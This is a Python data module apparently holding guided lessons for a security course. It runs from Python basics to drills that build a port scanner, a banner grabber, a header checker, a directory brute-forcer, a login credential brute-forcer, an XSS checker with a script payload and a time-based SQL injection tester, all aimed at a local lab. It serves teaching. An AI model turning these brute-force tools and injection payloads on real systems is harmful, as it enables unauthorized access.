"""Guided-build content: key points, step-by-step 'how to write it' with code, example runs.

Merged into /api/modules by server.py. Text fields support inline markup:
  **bold**   -> emphasised keyword
  `code`     -> inline code chip
Common code tokens (print(), sys.argv[1], ValueError, ...) are auto-styled in the UI.
"""

GUIDES = {
    # ================================================================ PYTHON
    "py00a": {
        "keypoints": [
            "Variables store values with one `=` sign: `target = \"127.0.0.1\"` (text has quotes, numbers do not).",
            "Writing a variable name by itself shows nothing — pass it to `print()`.",
            "Put an **f** right before the quote to fill `{target}` and `{port}` inside text.",
        ],
        "howto": [
            {"text": "Create two variables: one string (with quotes) and one integer (without quotes).",
             "code": r"""target = "127.0.0.1"
port = 80"""},
            {"text": "Print each variable with a label. The comma inside `print()` inserts one space automatically.",
             "code": r"""print("target:", target)
print("port:", port)"""},
            {"text": "Print the final summary line using an **f-string** so `{target}` and `{port}` get filled in.",
             "code": r"""print(f"Scanning {target}:{port}")"""},
        ],
        "example": {"cmd": "python3 vars.py",
                    "out": "target: 127.0.0.1\nport: 80\nScanning 127.0.0.1:80"},
    },
    "py00b": {
        "keypoints": [
            "Use **`==`** to compare values inside `if`, and **`=`** to store a value in a variable.",
            "Put a colon `:` at the end of `if` and `else`, and indent each body by **4 spaces**.",
            "Set `label` in both branches, then write one un-indented `print(f\"...\")` line below.",
        ],
        "howto": [
            {"text": "Keep the starter line that reads `port` as an integer from `sys.argv[1]`.",
             "code": r"""import sys
port = int(sys.argv[1])"""},
            {"text": "Check whether `port` is 80 or 443 and assign `label` inside each 4-space indented branch.",
             "code": r'''if port == 80 or port == 443:
    label = "web"
else:
    label = "other"'''},
            {"text": "Back at column 0 (no indentation), print the result with an f-string.",
             "code": r"""print(f"port {port}: {label}")"""},
        ],
        "example": {"cmd": "python3 decide.py 80",
                    "out": "port 80: web\n\n$ python3 decide.py 22\nport 22: other"},
    },
    "net01": {
        "keypoints": [
            "`socket.connect_ex((host, port)) == 0` means the TCP port is **OPEN**.",
            "Always set `s.settimeout(1.0)` before connecting so a dead port never stalls.",
            "`requests.get(url, timeout=3)` gives you `r.status_code` in one line.",
        ],
        "howto": [
            {"text": "Read `host`, `port` (as `int`), and `url` from `sys.argv` (already in the starter).",
             "code": r"""host = sys.argv[1]
port = int(sys.argv[2])
url = sys.argv[3]"""},
            {"text": "Open a TCP socket, set a 1-second timeout, and test `connect_ex == 0`.",
             "code": r"""with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.settimeout(1.0)
    is_open = s.connect_ex((host, port)) == 0
print("TCP: OPEN" if is_open else "TCP: CLOSED")"""},
            {"text": "Fetch the URL with `requests.get()` and print the HTTP status code.",
             "code": r"""r = requests.get(url, timeout=3)
print(f"HTTP: {r.status_code}")"""},
        ],
        "example": {"cmd": "python3 ping_lab.py 127.0.0.1 8199 http://127.0.0.1:8199/lab/",
                    "out": "TCP: OPEN\nHTTP: 200"},
    },
    "py01": {
        "keypoints": [
            "The script name is **sys.argv[0]** - the first word you typed is `sys.argv[1]`.",
            "Check `len(sys.argv) > 1` **before** reading `sys.argv[1]`, or Python raises `IndexError`.",
            "An f-string only fills `{name}` when the quote has an **f** in front: `f\"Hello, {name}!\"`.",
        ],
        "howto": [
            {"text": "Start the file with the import you need. For this lesson that is only `sys`.",
             "code": r"""import sys"""},
            {"text": "Decide the name. **If** the user passed a word, use it; **else** fall back to the "
                     "word `stranger`. The indented line under `if` belongs to it.",
             "code": r"""if len(sys.argv) > 1:
    name = sys.argv[1]
else:
    name = "stranger"""},
            {"text": "Print the answer as an f-string. The **f** before the quote lets `{name}` be "
                     "replaced by the variable's value.",
             "code": r"""print(f"Hello, {name}!")"""},
            {"text": "Put the pieces together at the bottom of the file - top to bottom, no functions needed.",
             "code": r"""import sys

if len(sys.argv) > 1:
    name = sys.argv[1]
else:
    name = "stranger"

print(f"Hello, {name}!")"""},
        ],
        "example": {"cmd": "python3 hello.py zoth",
                    "out": "Hello, zoth!\n\n$ python3 hello.py\nHello, stranger!"},
    },
    "py02": {
        "keypoints": [
            "Every item in `sys.argv` is **text**, even '3' - convert with `int()` before doing math.",
            "`/` gives a decimal, `//` throws the remainder away, `%` is the remainder itself.",
            "`print('sum:', a + b)` puts one **space** between the values for free.",
        ],
        "howto": [
            {"text": "Import `sys` and turn both arguments into real numbers. `int()` is the line "
                     "that makes `'7'` become 7.",
             "code": r"""import sys

a = int(sys.argv[1])
b = int(sys.argv[2])"""},
            {"text": "Do the math and print each result on its own line. The comma inside "
                     "`print()` separates label and value with a space.",
             "code": r"""print("sum:", a + b)
print("product:", a * b)"""},
            {"text": "Full script - run it with two numbers.",
             "code": r"""import sys

a = int(sys.argv[1])
b = int(sys.argv[2])

print("sum:", a + b)
print("product:", a * b)"""},
        ],
        "example": {"cmd": "python3 numbers.py 7 3", "out": "sum: 10\nproduct: 21"},
    },
    "py03": {
        "keypoints": [
            "`split(',')` cuts at each comma but **keeps the spaces** - `strip()` every piece.",
            "`'|'.join(pieces)` glues strings; `len(pieces)` counts the items.",
            "Loop, clean, **keep**: build a new list of the clean pieces instead of editing the old one.",
        ],
        "howto": [
            {"text": "Read the argument and split it into raw pieces at every comma.",
             "code": r"""raw = sys.argv[1].split(",")"""},
            {"text": "Make an empty list, loop over the raw pieces, strip each and keep the "
                     "non-empty ones. The `if` inside the `for` runs once per item.",
             "code": r"""clean = []
for piece in raw:
    piece = piece.strip()
    if piece:
        clean.append(piece)"""},
            {"text": "Print the joined result and how many pieces survived. `join` needs strings - "
                     "ours already are.",
             "code": r"""print("|".join(clean))
print("count:", len(clean))"""},
        ],
        "example": {"cmd": "python3 splitter.py \"80, 443, 8000\"",
                    "out": "80|443|8000\ncount: 3"},
    },
    "py04": {
        "keypoints": [
            "Collect into a **list** with `append()`, then `sorted(set(nums))` gives sorted, "
            "**unique** numbers.",
            "`if piece:` is a plain yes/no - is this string non-empty? It stops `int('')` from crashing.",
            "`' '.join(str(n) for n in uniq)` turns numbers back into printable text.",
        ],
        "howto": [
            {"text": "Split, strip, convert, collect. Skip blanks **before** `int()` so `int('')` never runs.",
             "code": r"""nums = []
for piece in sys.argv[1].split(","):
    piece = piece.strip()
    if piece:
        nums.append(int(piece))"""},
            {"text": "Remove doubles and sort in one line: `set()` drops repeats, `sorted()` orders the rest.",
             "code": r"""uniq = sorted(set(nums))"""},
            {"text": "Print the numbers as one space-separated string, then the count.",
             "code": r"""print("sorted:", " ".join(str(n) for n in uniq))
print("count:", len(uniq))"""},
        ],
        "example": {"cmd": "python3 lists.py \"3,1,2,3\"", "out": "sorted: 1 2 3\ncount: 3"},
    },
    "py05": {
        "keypoints": [
            "`range(1, n + 1)` includes n because the stop value is **never** included.",
            "Check the **most specific** case first: `% 15` before `% 3` and `% 5`.",
            "The first true branch runs; every other branch is skipped.",
        ],
        "howto": [
            {"text": "Get the upper number and loop from 1 to it. `range` stops before its second "
                     "value, so add 1 to reach n.",
             "code": r"""import sys

for n in range(1, int(sys.argv[1]) + 1):"""},
            {"text": "Indent the questions inside the loop. Ask about 15 first, then 3, then 5, "
                     "then fall back to the plain number.",
             "code": r"""    if n % 15 == 0:
        print("FizzBuzz")
    elif n % 3 == 0:
        print("Fizz")
    elif n % 5 == 0:
        print("Buzz")
    else:
        print(n)"""},
            {"text": "Full script - the loop line and the indented if-block make one piece.",
             "code": r"""import sys

for n in range(1, int(sys.argv[1]) + 1):
    if n % 15 == 0:
        print("FizzBuzz")
    elif n % 3 == 0:
        print("Fizz")
    elif n % 5 == 0:
        print("Buzz")
    else:
        print(n)"""},
        ],
        "example": {"cmd": "python3 fizz.py 5", "out": "1\n2\nFizz\n4\nBuzz"},
    },
    "py06": {
        "keypoints": [
            "`return` hands a value **back** to the caller; `print` only shows it and gives back `None`.",
            "A function's parameters and local variables are **invisible** outside it.",
            "Chain calls: `greet(shout(x))` - the return of the inner call becomes the argument of the outer one.",
        ],
        "howto": [
            {"text": "Define `shout`: one parameter, return the upper-cased text. No print inside - "
                     "the value goes back to the caller.",
             "code": r"""def shout(text):
    return text.upper()"""},
            {"text": "Define `greet`: one parameter, return the formatted string.",
             "code": r"""def greet(name):
    return f"Hello, {name}!"""""},
            {"text": "Call them: `shout(sys.argv[1])` returns the shouted name, pass that result "
                     "into `greet`, and print what `greet` returns.",
             "code": r"""print(greet(shout(sys.argv[1])))"""},
            {"text": "Full script. Note the functions are defined **before** they are called.",
             "code": r"""import sys


def shout(text):
    return text.upper()


def greet(name):
    return f"Hello, {name}!"


print(greet(shout(sys.argv[1])))"""},
        ],
        "example": {"cmd": "python3 greet.py zoth", "out": "Hello, ZOTH!"},
    },
    "py07": {
        "keypoints": [
            "`counts.get(word, 0) + 1` never crashes on a **new** word; `counts[word] + 1` raises `KeyError`.",
            "`sorted(counts)` sorts the **keys**; `counts[key]` hands you the number.",
            "`f'{w}={counts[w]}'` builds one `word=count` piece for the output line.",
        ],
        "howto": [
            {"text": "Empty dict, then loop over the words and update the count with `get`.",
             "code": r"""counts = {}
for word in sys.argv[1].split():
    counts[word] = counts.get(word, 0) + 1"""},
            {"text": "Build one `word=count` string per word, in sorted order, and join them with "
                     "single spaces.",
             "code": r"""print(" ".join(f"{w}={counts[w]}" for w in sorted(counts)))"""},
            {"text": "Full script.",
             "code": r"""import sys

counts = {}
for word in sys.argv[1].split():
    counts[word] = counts.get(word, 0) + 1

print(" ".join(f"{w}={counts[w]}" for w in sorted(counts)))"""},
        ],
        "example": {"cmd": "python3 count.py \"a b a c a\"", "out": "a=3 b=1 c=1"},
    },
    "py08": {
        "keypoints": [
            "`open()` raises **FileNotFoundError** before you get a file - the `try` must wrap the `open`.",
            "Catch `OSError` (file problems), **not** `Exception` - that would also catch your own typos.",
            "`sys.exit(1)` = failure, normal end = 0. `with open(...) as fh:` closes the file for you.",
        ],
        "howto": [
            {"text": "Guard the missing argument first: reading `sys.argv[1]` when nothing was "
                     "passed is an `IndexError` before `open()` even runs.",
             "code": r"""if len(sys.argv) < 2:
    print("cannot read: no path given")
    sys.exit(1)"""},
            {"text": "Try to open and read the lines inside `with`. `splitlines()` gives a list "
                     "of lines without the newline characters.",
             "code": r"""try:
    with open(sys.argv[1]) as fh:
        lines = fh.read().splitlines()
except OSError:
    print("cannot read: file not found")
    sys.exit(1)"""},
            {"text": "Print the count and the first line (guard against an empty file).",
             "code": r"""print("lines:", len(lines))
print("first:", lines[0] if lines else "")"""},
            {"text": "Full script, top to bottom.",
             "code": r"""import sys

if len(sys.argv) < 2:
    print("cannot read: no path given")
    sys.exit(1)

try:
    with open(sys.argv[1]) as fh:
        lines = fh.read().splitlines()
except OSError:
    print("cannot read: file not found")
    sys.exit(1)

print("lines:", len(lines))
print("first:", lines[0] if lines else "")"""},
        ],
        "example": {"cmd": "python3 reader.py demo.txt", "out": "lines: 3\nfirst: first line"},
    },
    "py09": {
        "keypoints": [
            "`ap.add_argument('-n', '--times', ...)` makes the value appear as **args.times** - the long name wins.",
            "`type=int` converts the text; `default=1` is used when the flag is not typed.",
            "`args = ap.parse_args()` is the line that **creates** args - before it, args does not exist.",
        ],
        "howto": [
            {"text": "Create the parser and add a required positional plus an optional flag.",
             "code": r"""ap = argparse.ArgumentParser()
ap.add_argument("name")
ap.add_argument("-n", "--times", type=int, default=1)"""},
            {"text": "Read the command line. argparse rejects unknown flags and fills the default "
                     "when -n is not typed.",
             "code": r"""args = ap.parse_args()"""},
            {"text": "Use the values as attributes on args - this is exactly where `args.timeout` "
                     "comes from in day01.",
             "code": r"""for _ in range(args.times):
    print(f"hello {args.name}")
print("repeated:", args.times)"""},
            {"text": "Full script.",
             "code": r"""import argparse

ap = argparse.ArgumentParser(description="greet someone several times")
ap.add_argument("name")
ap.add_argument("-n", "--times", type=int, default=1)
args = ap.parse_args()

for _ in range(args.times):
    print(f"hello {args.name}")
print("repeated:", args.times)"""},
        ],
        "example": {"cmd": "python3 flags.py ada -n 2",
                    "out": "hello ada\nhello ada\nrepeated: 2"},
    },

    # ================================================================ DRILLS
    "day01": {
        "keypoints": [
            "In `main` the timeout lives at **args.timeout**; `timeout` alone exists only inside `grab_banner`.",
            "HTTP servers say nothing until you send `HEAD / HTTP/1.0` plus a blank line; then `recv()` returns the status line.",
            "One change, one run: `python3 portscanner.py 127.0.0.1 -p {PORT} -t 0.5` after every edit.",
        ],
        "howto": [
            {"text": "Fix the name error at the call site. In `main`, the only name that holds the "
                     "-t value is `args.timeout` - pass that.",
             "code": r"""grab_banner(ip, port, args.timeout)    # not: grab_banner(ip, port, timeout)"""},
            {"text": "Make `grab_banner` speak HTTP before it listens. Add one line right after "
                     "`s.connect(...)`, before the `recv()` line.",
             "code": r"""s.connect((ip, port))
s.sendall(b"HEAD / HTTP/1.0\r\n\r\n")       # the blank line ends the request
banner = s.recv(1024).decode("utf-8", errors="ignore").strip()"""},
            {"text": "Narrow the except so your own typos raise a traceback instead of printing "
                     "as a network error.",
             "code": r"""except OSError as e:
    print(f"[-] {ip}:{port} -> {e}")"""},
            {"text": "Run it and read the output: lab port `{PORT}` should show an HTTP status line "
                     "right under the open line.",
             "code": r"""python3 portscanner.py 127.0.0.1 -p {PORT} -t 0.5"""},
        ],
        "example": {"cmd": "python3 portscanner.py 127.0.0.1 -p {PORT} -t 0.5",
                    "out": "[+]  {PORT}/tcp open\n    127.0.0.1:{PORT} -> HTTP/1.0 200 OK\n\n[*] 1 open of 1 ports on 127.0.0.1 in 0.03s"},
    },
    "day02": {
        "keypoints": [
            "`socket.create_connection((host, port), timeout=t)` does socket + timeout + connect in one call.",
            "Send `b\"HEAD / HTTP/1.0\\r\\n\\r\\n\"` **first**, then `recv(1024)`; catch `OSError` for silent or closed ports.",
            "Only the first line matters: `data.decode(...).splitlines()[0]`.",
        ],
        "howto": [
            {"text": "Build the CLI with argparse: host, a comma list of ports, and -t timeout.",
             "code": r"""ap = argparse.ArgumentParser()
ap.add_argument("host")
ap.add_argument("ports")
ap.add_argument("-t", "--timeout", type=float, default=2.0)
args = ap.parse_args()"""},
            {"text": "One helper per port: connect, send the probe, read, decode, take the first "
                     "line; `OSError` means no banner.",
             "code": r"""def grab(host, port, timeout):
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(PROBE)
            data = s.recv(1024)
    except OSError:
        return None
    lines = data.decode("utf-8", errors="ignore").strip().splitlines()
    return lines[0] if lines else None"""},
            {"text": "Loop the ports and print one line each - banner or '(no banner)'.",
             "code": r"""for port in parse_ports(args.ports):
    banner = grab(args.host, port, args.timeout)
    print(f"{args.host}:{port}  {banner}" if banner else f"{args.host}:{port}  (no banner)")"""},
        ],
        "example": {"cmd": "python3 banner.py 127.0.0.1 {PORT},{PORT2} -t 1",
                    "out": "127.0.0.1:{PORT}  HTTP/1.0 200 OK\n127.0.0.1:{PORT2}  HTTP/1.1 200 OK"},
    },
    "day03": {
        "keypoints": [
            "`r = requests.get(url, timeout=5)` gives you `r.status_code`, `r.headers` and `r.text`.",
            "Header names are **case-insensitive** - lowercase your copy of the headers before looking.",
            "The finding is the **missing** header: print what it would have stopped.",
        ],
        "howto": [
            {"text": "Request the URL inside try/except so a dead host prints one clean line.",
             "code": r"""try:
    r = requests.get(url, timeout=5)
except requests.RequestException as e:
    print(f"[-] request failed: {e}")
    return 1"""},
            {"text": "Keep a list of (header, why-it-matters) and loop over it with lowercased keys.",
             "code": r"""SECURITY = [("Content-Security-Policy", "blocks XSS"),
            ("X-Frame-Options", "stops clickjacking")]
hdrs = {k.lower(): v for k, v in r.headers.items()}
for name, why in SECURITY:
    if name.lower() in hdrs:
        print(f"[+] {name} present: {hdrs[name.lower()]}")
    else:
        print(f"[-] {name} MISSING - {why}")"""},
            {"text": "Print the status line first so the report starts with what the server said.",
             "code": r"""print(f"[*] {url} -> HTTP {r.status_code}")"""},
        ],
        "example": {"cmd": "python3 headers.py http://127.0.0.1:8199/lab/",
                    "out": "[*] http://127.0.0.1:8199/lab/ -> HTTP 200\n[+] X-Content-Type-Options present: nosniff\n[-] Content-Security-Policy MISSING - blocks injected scripts (XSS)"},
    },
    "day04": {
        "keypoints": [
            "`allow_redirects=False` keeps a 301/302 visible instead of letting requests chase it to a 404.",
            "Keep `INTERESTING = {200, 204, 301, 302, 307, 401, 403}` and drop 404s. A **403 is still a finding**.",
            "Build the URL with `base.rstrip('/') + '/' + word`.",
        ],
        "howto": [
            {"text": "Read the wordlist, skipping blanks and # comments.",
             "code": r"""with open(args.wordlist, encoding="utf-8") as fh:
    words = [ln.strip() for ln in fh if ln.strip() and not ln.strip().startswith("#")]"""},
            {"text": "One `check()` per word: GET with a timeout and no redirects; return "
                     "(url, status) only for interesting codes.",
             "code": r"""def check(base, word, timeout):
    url = base.rstrip("/") + "/" + word
    try:
        r = requests.get(url, timeout=timeout, allow_redirects=False)
    except requests.RequestException:
        return None
    return (url, r.status_code) if r.status_code in INTERESTING else None"""},
            {"text": "Fan the words out over a thread pool and print the hits.",
             "code": r"""with ThreadPoolExecutor(max_workers=args.workers) as ex:
    for res in ex.map(lambda w: check(args.base_url, w, args.timeout), words):
        if res:
            print(f"[{res[1]}] {res[0]}")"""},
        ],
        "example": {"cmd": "python3 dirbrute.py http://127.0.0.1:8199/lab/ wordlist.txt",
                    "out": "[200] http://127.0.0.1:8199/lab/admin\n[200] http://127.0.0.1:8199/lab/robots.txt\n[403] http://127.0.0.1:8199/lab/.git"},
    },
    "day05": {
        "keypoints": [
            "`requests.Session()` keeps cookies across attempts - one visitor, not many.",
            "Success is a **difference** (the word Welcome, a dashboard URL), not the status code - failed logins are 200 too.",
            "Stop at the first hit: print `FOUND user:password` and return 0.",
        ],
        "howto": [
            {"text": "Load both wordlists into lists of strings.",
             "code": r"""users = [ln.strip() for ln in open(users_file) if ln.strip()]
passwords = [ln.strip() for ln in open(passes_file) if ln.strip()]"""},
            {"text": "One session per user; POST the two form fields; check the success signal in "
                     "the body or the final URL.",
             "code": r"""for user in users:
    with requests.Session() as s:
        for pwd in passwords:
            r = s.post(url, data={"username": user, "password": pwd}, timeout=5)
            if "Welcome" in r.text or "dashboard" in r.url:
                print(f"[+] FOUND {user}:{pwd}")
                return 0"""},
            {"text": "When both loops finish with no hit, say so and return 1.",
             "code": r"""print("[-] no working credentials")
return 1"""},
        ],
        "example": {"cmd": "python3 formbrute.py http://127.0.0.1:8199/lab/login users.txt passwords.txt",
                    "out": "[+] FOUND admin:letmein"},
    },
    "day06": {
        "keypoints": [
            "Compare the **exact payload** in `r.text`; a safe page shows `&lt;script&gt;` instead.",
            "`requests.get(url, params={param: PAYLOAD})` URL-encodes the payload for you.",
            "Print one verdict word: **VULNERABLE** or **SAFE**.",
        ],
        "howto": [
            {"text": "Set the payload constant at the top of the file.",
             "code": r'''PAYLOAD = "<script>alert(1)</script>"'''},
            {"text": "Send it as the named parameter and compare the body to the exact payload.",
             "code": r"""r = requests.get(url, params={param: PAYLOAD}, timeout=5)
if PAYLOAD in r.text:
    print(f"[+] VULNERABLE: {param} reflects the payload unescaped")
else:
    print("[-] SAFE: payload not found raw in the response")"""},
            {"text": "Wrap the request in try/except `requests.RequestException` and return 1 on "
                     "failure so a dead host is not a silent 'SAFE'.",
             "code": r"""try:
    r = requests.get(url, params={param: PAYLOAD}, timeout=5)
except requests.RequestException as e:
    print(f"[-] request failed: {e}")
    return 1"""},
        ],
        "example": {"cmd": "python3 xsscheck.py http://127.0.0.1:8199/lab/search q",
                    "out": "[+] VULNERABLE: q reflects the payload unescaped"},
    },
    "day07": {
        "keypoints": [
            "Measure a **baseline** (benign id=1) and a **sleep payload**; the finding is the **delta**.",
            "Time each request with `time.perf_counter()` and take the min of repeated runs.",
            "Sleep 2s in the payload, flag delta > 1s: **VULNERABLE**, else **SAFE**.",
        ],
        "howto": [
            {"text": "A small helper that times one GET.",
             "code": r"""def timed_get(session, url, param, value):
    t0 = time.perf_counter()
    session.get(url, params={param: value}, timeout=10)
    return time.perf_counter() - t0"""},
            {"text": "Baseline twice, payload twice, and keep the minimum of each - the fastest "
                     "run is the real cost without jitter.",
             "code": r"""baseline = min(timed_get(session, url, param, "1") for _ in range(2))
injected = min(timed_get(session, url, param, "1' AND SLEEP(2)--") for _ in range(2))"""},
            {"text": "Compare the difference and print exactly one verdict word.",
             "code": r"""delta = injected - baseline
if delta > 1.0:
    print(f"[+] VULNERABLE: sleep payload added {delta:.2f}s (baseline {baseline:.2f}s)")
else:
    print(f"[-] SAFE: no meaningful delay ({delta:+.2f}s)")"""},
        ],
        "example": {"cmd": "python3 sqli_time.py http://127.0.0.1:8199/lab/item id",
                    "out": "[+] VULNERABLE: sleep payload added 1.50s (baseline 0.01s)"},
    },
}
